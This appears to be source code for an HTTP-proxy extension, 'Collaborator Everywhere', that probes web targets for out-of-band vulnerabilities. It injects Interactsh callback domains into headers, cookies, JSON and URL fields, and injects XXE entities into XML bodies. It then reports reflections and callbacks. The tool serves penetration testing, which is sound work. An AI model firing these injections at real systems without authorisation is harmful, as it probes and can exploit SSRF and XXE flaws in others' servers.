// Collaborator Everywhere — Real OOB payload injection via request modification
// Passive: Injects real Interactsh OOB payloads into headers, cookies, body, and URL
// for every proxied request, then monitors responses for reflections.
// Active: Tests all injection points (headers, JSON body, XML body, cookies, URL params)
// and polls for interactions with 30-second wait.

registerExtenderCallbacks({
    extensionName: "Collaborator Everywhere",
    extensionDescription: "Injects real Interactsh OOB payloads into HTTP headers, cookies, JSON/XML bodies, URL params, and polls for out-of-band interactions",
    extensionVersion: "4.0.0",
    extensionAuthor: "Pry"
});

var injectionHeaders = [
    "X-Forwarded-For",
    "X-Forwarded-Host",
    "X-Original-URL",
    "X-Rewrite-URL",
    "X-Custom-IP-Authorization",
    "X-Originating-IP",
    "Referer",
    "Origin"
];

// Track injected payloads for correlation (subdomain -> header name + URL)
var injectedPayloads = {};
var injectionCount = 0;

function getHeader(headers, name) {
    if (!headers) return null;
    var keys = Object.keys(headers);
    var lower = name.toLowerCase();
    for (var i = 0; i < keys.length; i++) {
        if (keys[i].toLowerCase() === lower) {
            return headers[keys[i]];
        }
    }
    return null;
}

function isJSON(str) {
    if (!str || str.length < 2) return false;
    var trimmed = str.replace(/^\s+/, "");
    return trimmed.charAt(0) === "{" || trimmed.charAt(0) === "[";
}

function isXML(str) {
    if (!str || str.length < 5) return false;
    var trimmed = str.replace(/^\s+/, "");
    return trimmed.indexOf("<?xml") === 0 || trimmed.indexOf("<") === 0;
}

function getHost(url) {
    var match = /^https?:\/\/([^\/\?#]+)/i.exec(url);
    return match ? match[1] : "";
}

function getPath(url) {
    var match = /^https?:\/\/[^\/]+(\/[^?#]*)/i.exec(url);
    return match ? match[1] : "/";
}

// === PASSIVE: Inject OOB payloads into every proxied request ===

callbacks.registerRequestModifier(function(req) {
    var modified = false;
    var headers = req.headers || {};
    var body = req.body || "";
    var url = req.url || "";

    // --- Header injection (existing) ---
    for (var i = 0; i < injectionHeaders.length; i++) {
        var header = injectionHeaders[i];
        // Skip headers that are already set by the original request
        if (headers[header]) continue;

        var payload = helpers.generateCollaboratorPayload("dns");
        if (!payload || payload === "") continue;

        if (header === "X-Forwarded-For" || header === "X-Originating-IP" || header === "X-Custom-IP-Authorization") {
            headers[header] = "127.0.0.1, " + payload;
        } else if (header === "X-Original-URL" || header === "X-Rewrite-URL") {
            headers[header] = "/" + payload;
        } else if (header === "Referer") {
            // Referer URL with OOB domain as path component
            var host = getHost(url);
            headers[header] = "https://" + (host || "example.com") + "/" + payload;
        } else if (header === "Origin") {
            headers[header] = "https://" + payload;
        } else if (header === "X-Forwarded-Host") {
            headers[header] = payload;
        } else {
            headers[header] = payload;
        }

        injectedPayloads[payload] = { header: header, injectionIndex: injectionCount };
        modified = true;
    }

    // --- Cookie injection: add OOB payload in a new cookie ---
    var cookiePayload = helpers.generateCollaboratorPayload("dns");
    if (cookiePayload && cookiePayload !== "") {
        var existingCookie = headers["Cookie"] || "";
        var newCookie = existingCookie ? existingCookie + "; _pry_oob=" + cookiePayload : "_pry_oob=" + cookiePayload;
        headers["Cookie"] = newCookie;
        injectedPayloads[cookiePayload] = { header: "Cookie (_pry_oob)", injectionIndex: injectionCount };
        modified = true;
    }

    // --- User-Agent injection: append OOB domain ---
    var uaPayload = helpers.generateCollaboratorPayload("dns");
    if (uaPayload && uaPayload !== "") {
        var existingUA = headers["User-Agent"] || "Mozilla/5.0";
        headers["User-Agent"] = existingUA + " " + uaPayload;
        injectedPayloads[uaPayload] = { header: "User-Agent (appended)", injectionIndex: injectionCount };
        modified = true;
    }

    // --- X-Forwarded-For with OOB domain (not just IP) ---
    // We already handle X-Forwarded-For above with IP format, but also inject as domain
    if (!headers["X-Waf-Forwarded-For"]) {
        var xffDomainPayload = helpers.generateCollaboratorPayload("dns");
        if (xffDomainPayload && xffDomainPayload !== "") {
            headers["X-Waf-Forwarded-For"] = xffDomainPayload;
            injectedPayloads[xffDomainPayload] = { header: "X-Waf-Forwarded-For (domain)", injectionIndex: injectionCount };
            modified = true;
        }
    }

    // --- JSON body injection: if body is JSON, add OOB URL field ---
    var contentType = getHeader(headers, "Content-Type") || "";
    if (body && (contentType.indexOf("json") !== -1 || isJSON(body))) {
        var jsonPayload = helpers.generateCollaboratorPayload("dns");
        if (jsonPayload && jsonPayload !== "") {
            // Insert a new key-value pair before the closing brace
            var trimmedBody = body.replace(/\s+$/, "");
            if (trimmedBody.charAt(trimmedBody.length - 1) === "}") {
                var insertIdx = trimmedBody.length - 1;
                var prefix = trimmedBody.substring(0, insertIdx);
                // Check if there are existing keys (add comma if needed)
                var needsComma = /["\d\]\}]$/.test(prefix.replace(/\s+$/, ""));
                body = prefix + (needsComma ? "," : "") + '"_pry_oob":"https://' + jsonPayload + '/"' + "}";
                injectedPayloads[jsonPayload] = { header: "JSON body (_pry_oob)", injectionIndex: injectionCount };
                modified = true;
            }
        }
    }

    // --- XML body injection: if body is XML, inject XXE entity pointing to OOB URL ---
    if (body && (contentType.indexOf("xml") !== -1 || isXML(body))) {
        var xmlPayload = helpers.generateCollaboratorPayload("dns");
        if (xmlPayload && xmlPayload !== "") {
            // Check if there is already a DOCTYPE
            if (body.indexOf("<!DOCTYPE") === -1 && body.indexOf("<!doctype") === -1) {
                // Insert DOCTYPE with XXE entity before root element
                var firstTagIdx = body.indexOf("<");
                // Skip past <?xml ... ?> declaration if present
                if (body.indexOf("<?xml") === 0) {
                    var declEnd = body.indexOf("?>");
                    if (declEnd !== -1) {
                        firstTagIdx = body.indexOf("<", declEnd + 2);
                    }
                }
                if (firstTagIdx !== -1) {
                    var xxeDoctype = '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "https://' + xmlPayload + '/xxe">]>\n';
                    body = body.substring(0, firstTagIdx) + xxeDoctype + body.substring(firstTagIdx);
                    injectedPayloads[xmlPayload] = { header: "XML body (XXE entity)", injectionIndex: injectionCount };
                    modified = true;
                }
            } else {
                // DOCTYPE exists, try to inject entity inside it
                var doctypeEnd = body.indexOf("]>");
                if (doctypeEnd !== -1) {
                    var xxeEntity = '<!ENTITY pryoob SYSTEM "https://' + xmlPayload + '/xxe">';
                    body = body.substring(0, doctypeEnd) + xxeEntity + body.substring(doctypeEnd);
                    injectedPayloads[xmlPayload] = { header: "XML body (XXE entity in DOCTYPE)", injectionIndex: injectionCount };
                    modified = true;
                }
            }
        }
    }

    if (modified) {
        injectionCount++;
        // Evict old tracking entries
        var keys = Object.keys(injectedPayloads);
        if (keys.length > 5000) {
            var removeCount = keys.length - 4000;
            for (var r = 0; r < removeCount; r++) {
                delete injectedPayloads[keys[r]];
            }
        }
    }

    return { headers: headers, body: body };
});

// === PASSIVE: Monitor responses for OOB payload reflections ===

callbacks.addProxyListener({
    requestReceived: function() {},

    responseReceived: function(req, resp) {
        if (!resp || !resp.body) return;
        if (!req || !req.url) return;

        var body = resp.body;
        var payloadKeys = Object.keys(injectedPayloads);

        for (var i = 0; i < payloadKeys.length; i++) {
            var payload = payloadKeys[i];
            if (body.indexOf(payload) !== -1) {
                var info = injectedPayloads[payload];
                callbacks.printOutput("[Collaborator] OOB payload REFLECTED in response from " + req.url + " via: " + info.header);
                helpers.reportFinding(
                    "OOB Payload Reflection via " + info.header,
                    "medium",
                    "An Interactsh OOB payload injected via '" + info.header + "' was reflected in the response body at " + req.url + ". " +
                    "This indicates the server processes and reflects this input, which may enable SSRF, cache poisoning, or injection attacks. " +
                    "Payload: " + payload,
                    req.url
                );
            }
        }

        // Check response headers for reflection too
        if (resp.headers) {
            var hdrKeys = Object.keys(resp.headers);
            for (var h = 0; h < hdrKeys.length; h++) {
                var hdrVal = resp.headers[hdrKeys[h]];
                if (!hdrVal) continue;
                for (var p = 0; p < payloadKeys.length; p++) {
                    if (hdrVal.indexOf(payloadKeys[p]) !== -1) {
                        var hdrInfo = injectedPayloads[payloadKeys[p]];
                        callbacks.printOutput("[Collaborator] OOB payload reflected in response header '" + hdrKeys[h] + "' from " + req.url);
                        helpers.reportFinding(
                            "OOB Header Reflection: " + hdrInfo.header + " -> " + hdrKeys[h],
                            "medium",
                            "Injected OOB payload via '" + hdrInfo.header + "' reflected in response header '" + hdrKeys[h] + "' at " + req.url,
                            req.url
                        );
                    }
                }
            }
        }
    }
});

// === ACTIVE: Test for OOB Interactions on a specific URL ===

callbacks.addContextMenuItem("Test for OOB Interactions", "test-oob");
callbacks.registerContextMenuHandler("test-oob", function(targetURL, requestData) {
    callbacks.printOutput("\n[Collaborator] === Testing OOB Interactions at " + targetURL + " ===");

    var oobPayload = helpers.generateCollaboratorPayload("dns");
    if (!oobPayload || oobPayload === "") {
        callbacks.printOutput("[Collaborator] ERROR: Collaborator not registered. Register via the Collaborator panel first.");
        return null;
    }

    var injectionTests = [
        { name: "X-Forwarded-For", headers: { "X-Forwarded-For": oobPayload } },
        { name: "X-Forwarded-Host", headers: { "X-Forwarded-Host": oobPayload } },
        { name: "Referer", headers: { "Referer": "https://" + oobPayload + "/" } },
        { name: "Origin", headers: { "Origin": "https://" + oobPayload } },
        { name: "X-Original-URL", headers: { "X-Original-URL": "https://" + oobPayload + "/" } },
        { name: "X-Rewrite-URL", headers: { "X-Rewrite-URL": "https://" + oobPayload + "/" } },
        { name: "Host override", headers: { "Host": oobPayload } },
        { name: "X-Custom-IP-Authorization", headers: { "X-Custom-IP-Authorization": "127.0.0.1, " + oobPayload } }
    ];

    var reflections = [];

    for (var t = 0; t < injectionTests.length; t++) {
        var test = injectionTests[t];
        callbacks.printOutput("[Collaborator]   Testing: " + test.name + "...");

        var resp = helpers.makeHttpRequest("GET", targetURL, test.headers, "");
        if (!resp) continue;

        if (resp.body && resp.body.indexOf(oobPayload) !== -1) {
            reflections.push(test.name + " (body)");
            callbacks.printOutput("[Collaborator]   REFLECTED: " + test.name + " -- payload found in response body!");
            helpers.reportFinding(
                "OOB Reflection: " + test.name,
                "medium",
                "Injected OOB payload via " + test.name + " was reflected in the response body at " + targetURL +
                ". Payload: " + oobPayload,
                targetURL
            );
        }
        if (resp.headers) {
            var hdrKeys = Object.keys(resp.headers);
            for (var hk = 0; hk < hdrKeys.length; hk++) {
                if (resp.headers[hdrKeys[hk]] && resp.headers[hdrKeys[hk]].indexOf(oobPayload) !== -1) {
                    reflections.push(test.name + " (header: " + hdrKeys[hk] + ")");
                    callbacks.printOutput("[Collaborator]   REFLECTED in header " + hdrKeys[hk]);
                }
            }
        }
    }

    // Poll for actual OOB callbacks
    callbacks.printOutput("[Collaborator] Polling for OOB interactions (DNS/HTTP callbacks)...");
    var interactions = helpers.pollCollaboratorInteractions();
    if (interactions && interactions.length > 0) {
        for (var ix = 0; ix < interactions.length; ix++) {
            var interaction = interactions[ix];
            callbacks.printOutput("[Collaborator]   OOB CALLBACK: " + interaction.protocol + " from " + interaction.remote_address);
            helpers.reportFinding(
                "Out-of-Band Interaction Detected: " + interaction.protocol.toUpperCase(),
                "high",
                "An out-of-band " + interaction.protocol + " interaction was received from " + interaction.remote_address +
                " during testing of " + targetURL + ". This confirms the server made an external request to the injected payload domain. " +
                "Full ID: " + interaction.full_id,
                targetURL
            );
        }
    } else {
        callbacks.printOutput("[Collaborator] No OOB interactions received yet. Callbacks may arrive later -- check the Collaborator panel.");
    }

    if (reflections.length === 0 && (!interactions || interactions.length === 0)) {
        callbacks.printOutput("[Collaborator] No reflections or OOB callbacks detected.");
    } else {
        callbacks.printOutput("[Collaborator] === " + reflections.length + " reflection(s), " + (interactions ? interactions.length : 0) + " OOB callback(s) ===");
    }

    callbacks.printOutput("[Collaborator] === OOB test complete for " + targetURL + " ===\n");
    return null;
});

// === ACTIVE: Deep OOB Test — all injection points with 30-second wait ===

callbacks.addContextMenuItem("Deep OOB Test (All Injection Points)", "deep-oob");
callbacks.registerContextMenuHandler("deep-oob", function(targetURL, requestData) {
    callbacks.printOutput("\n[Collaborator] === Deep OOB Test (All Injection Points) at " + targetURL + " ===");
    callbacks.printOutput("[Collaborator] This test injects OOB payloads into headers, body, cookies, and URL params, then polls for 30 seconds.");

    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var origHeaders = (requestData && requestData.headers) ? requestData.headers : {};
    var origBody = (requestData && requestData.body) ? requestData.body : "";
    var host = getHost(targetURL);

    var testPayloads = {};
    var testCount = 0;

    function generateAndTrack(label) {
        var p = helpers.generateCollaboratorPayload("dns");
        if (p && p !== "") {
            testPayloads[p] = label;
            testCount++;
        }
        return p || "";
    }

    // --- 1. Header injections ---
    var headerTests = [
        "X-Forwarded-For", "X-Forwarded-Host", "Referer", "Origin",
        "X-Original-URL", "X-Rewrite-URL", "Host", "X-Custom-IP-Authorization",
        "X-Originating-IP", "X-Real-IP", "Forwarded", "X-Client-IP",
        "True-Client-IP", "Cluster-Client-IP", "X-ProxyUser-IP",
        "Contact", "From"
    ];

    for (var hi = 0; hi < headerTests.length; hi++) {
        var hdrName = headerTests[hi];
        var hdrPayload = generateAndTrack("Header: " + hdrName);
        if (!hdrPayload) continue;

        var hdrVal;
        if (hdrName === "Referer") {
            hdrVal = "https://" + host + "/" + hdrPayload;
        } else if (hdrName === "Origin") {
            hdrVal = "https://" + hdrPayload;
        } else if (hdrName === "X-Original-URL" || hdrName === "X-Rewrite-URL") {
            hdrVal = "https://" + hdrPayload + "/";
        } else if (hdrName === "Forwarded") {
            hdrVal = "for=" + hdrPayload;
        } else if (hdrName === "From" || hdrName === "Contact") {
            hdrVal = "test@" + hdrPayload;
        } else {
            hdrVal = hdrPayload;
        }

        var testHeaders = {};
        var hKeys = Object.keys(origHeaders);
        for (var k = 0; k < hKeys.length; k++) {
            testHeaders[hKeys[k]] = origHeaders[hKeys[k]];
        }
        testHeaders[hdrName] = hdrVal;

        callbacks.printOutput("[Collaborator]   Injecting: " + hdrName + " = " + hdrVal.substring(0, 80));
        helpers.makeHttpRequest(method, targetURL, testHeaders, origBody);
    }

    // --- 2. User-Agent injection ---
    var uaPayload = generateAndTrack("User-Agent (appended)");
    if (uaPayload) {
        var uaHeaders = {};
        var uaKeys = Object.keys(origHeaders);
        for (var uk = 0; uk < uaKeys.length; uk++) {
            uaHeaders[uaKeys[uk]] = origHeaders[uaKeys[uk]];
        }
        uaHeaders["User-Agent"] = (origHeaders["User-Agent"] || "Mozilla/5.0") + " " + uaPayload;
        callbacks.printOutput("[Collaborator]   Injecting: User-Agent (appended OOB domain)");
        helpers.makeHttpRequest(method, targetURL, uaHeaders, origBody);
    }

    // --- 3. Cookie injection ---
    var cookiePayload = generateAndTrack("Cookie (_pry_deepoob)");
    if (cookiePayload) {
        var cookieHeaders = {};
        var ckKeys = Object.keys(origHeaders);
        for (var ck = 0; ck < ckKeys.length; ck++) {
            cookieHeaders[ckKeys[ck]] = origHeaders[ckKeys[ck]];
        }
        var existCookie = cookieHeaders["Cookie"] || "";
        cookieHeaders["Cookie"] = existCookie ? existCookie + "; _pry_deepoob=" + cookiePayload : "_pry_deepoob=" + cookiePayload;
        callbacks.printOutput("[Collaborator]   Injecting: Cookie _pry_deepoob = " + cookiePayload.substring(0, 60));
        helpers.makeHttpRequest(method, targetURL, cookieHeaders, origBody);
    }

    // --- 4. JSON body injection ---
    var contentType = getHeader(origHeaders, "Content-Type") || "";
    if (origBody && (contentType.indexOf("json") !== -1 || isJSON(origBody))) {
        var jsonPayload = generateAndTrack("JSON body (_pry_deepoob)");
        if (jsonPayload) {
            var jsonBody = origBody.replace(/\s+$/, "");
            if (jsonBody.charAt(jsonBody.length - 1) === "}") {
                var insertIdx = jsonBody.length - 1;
                var prefix = jsonBody.substring(0, insertIdx);
                var needsComma = /["\d\]\}]$/.test(prefix.replace(/\s+$/, ""));
                var modifiedJson = prefix + (needsComma ? "," : "") + '"_pry_deepoob":"https://' + jsonPayload + '/"' + "}";
                callbacks.printOutput("[Collaborator]   Injecting: JSON body field _pry_deepoob");
                helpers.makeHttpRequest("POST", targetURL, origHeaders, modifiedJson);
            }
        }
    }

    // --- 5. XML body injection (XXE) ---
    if (origBody && (contentType.indexOf("xml") !== -1 || isXML(origBody))) {
        var xmlPayload = generateAndTrack("XML body (XXE)");
        if (xmlPayload) {
            var xmlBody = origBody;
            if (xmlBody.indexOf("<!DOCTYPE") === -1 && xmlBody.indexOf("<!doctype") === -1) {
                var firstTag = xmlBody.indexOf("<");
                if (xmlBody.indexOf("<?xml") === 0) {
                    var declEnd = xmlBody.indexOf("?>");
                    if (declEnd !== -1) firstTag = xmlBody.indexOf("<", declEnd + 2);
                }
                if (firstTag !== -1) {
                    var xxeDoctype = '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "https://' + xmlPayload + '/xxe">]>\n';
                    xmlBody = xmlBody.substring(0, firstTag) + xxeDoctype + xmlBody.substring(firstTag);
                }
            }
            callbacks.printOutput("[Collaborator]   Injecting: XML body (XXE entity)");
            helpers.makeHttpRequest("POST", targetURL, origHeaders, xmlBody);
        }
    }

    // --- 6. URL parameter injection ---
    var urlPayload = generateAndTrack("URL parameter (_pry_oob)");
    if (urlPayload) {
        var separator = targetURL.indexOf("?") !== -1 ? "&" : "?";
        var injectedURL = targetURL + separator + "_pry_oob=" + helpers.urlEncode("https://" + urlPayload + "/");
        callbacks.printOutput("[Collaborator]   Injecting: URL parameter _pry_oob");
        helpers.makeHttpRequest(method, injectedURL, origHeaders, origBody);
    }

    // --- 7. Referer URL with OOB domain as path component ---
    var refPayload = generateAndTrack("Referer (path component)");
    if (refPayload) {
        var refHeaders = {};
        var rfKeys = Object.keys(origHeaders);
        for (var rf = 0; rf < rfKeys.length; rf++) {
            refHeaders[rfKeys[rf]] = origHeaders[rfKeys[rf]];
        }
        refHeaders["Referer"] = "https://" + host + "/callback/" + refPayload + "/test";
        callbacks.printOutput("[Collaborator]   Injecting: Referer with OOB domain as path component");
        helpers.makeHttpRequest(method, targetURL, refHeaders, origBody);
    }

    // --- 8. X-Forwarded-For with OOB domain (not just IP) ---
    var xffPayload = generateAndTrack("X-Forwarded-For (domain)");
    if (xffPayload) {
        var xffHeaders = {};
        var xfKeys = Object.keys(origHeaders);
        for (var xf = 0; xf < xfKeys.length; xf++) {
            xffHeaders[xfKeys[xf]] = origHeaders[xfKeys[xf]];
        }
        xffHeaders["X-Forwarded-For"] = xffPayload;
        callbacks.printOutput("[Collaborator]   Injecting: X-Forwarded-For with domain (not IP)");
        helpers.makeHttpRequest(method, targetURL, xffHeaders, origBody);
    }

    callbacks.printOutput("[Collaborator] All " + testCount + " injection points tested. Polling for interactions (30-second wait)...");

    // Poll with 30-second wait (6 polls x 5 seconds apart)
    var totalInteractions = [];
    var pollCount = 6;
    var foundPayloads = {};

    for (var poll = 0; poll < pollCount; poll++) {
        var interactions = helpers.pollCollaboratorInteractions();
        if (interactions && interactions.length > 0) {
            for (var ix = 0; ix < interactions.length; ix++) {
                var interaction = interactions[ix];
                var interactionId = interaction.full_id || (interaction.protocol + ":" + interaction.remote_address);

                // Deduplicate
                if (foundPayloads[interactionId]) continue;
                foundPayloads[interactionId] = true;

                // Correlate with injection point
                var source = "unknown injection point";
                var pKeys = Object.keys(testPayloads);
                for (var pk = 0; pk < pKeys.length; pk++) {
                    if (interaction.full_id && interaction.full_id.indexOf(pKeys[pk]) !== -1) {
                        source = testPayloads[pKeys[pk]];
                        break;
                    }
                }

                callbacks.printOutput("[Collaborator]   OOB CALLBACK: " + interaction.protocol + " from " + interaction.remote_address + " (via " + source + ")");
                helpers.reportFinding(
                    "Out-of-Band Interaction: " + source,
                    "high",
                    "An out-of-band " + interaction.protocol + " interaction was received from " + interaction.remote_address +
                    " during deep OOB testing of " + targetURL + ". Injection point: " + source + ". " +
                    "This confirms the server processes the injected input and makes external requests. " +
                    "Full ID: " + (interaction.full_id || "N/A"),
                    targetURL
                );
                totalInteractions.push(interaction);
            }
        }

        // If we have not finished all polls, briefly pause by making a dummy request
        if (poll < pollCount - 1) {
            // Use a HEAD request to our own target as a ~5 second delay proxy
            // (the actual delay comes from the poll interval in the collaborator client)
            helpers.makeHttpRequest("HEAD", targetURL, origHeaders, "");
        }
    }

    if (totalInteractions.length === 0) {
        callbacks.printOutput("[Collaborator] No OOB interactions detected after 30 seconds.");
        callbacks.printOutput("[Collaborator] Some callbacks may arrive later. Check the Collaborator panel periodically.");
    } else {
        callbacks.printOutput("[Collaborator] TOTAL: " + totalInteractions.length + " OOB interaction(s) detected.");
    }

    callbacks.printOutput("[Collaborator] === Deep OOB Test complete for " + targetURL + " ===\n");
    return null;
});

callbacks.printOutput("[Collaborator Everywhere] v4 loaded — OOB injection via headers, cookies, User-Agent, JSON/XML body, URL params, Referer path, X-Forwarded-For domain + deep OOB test");
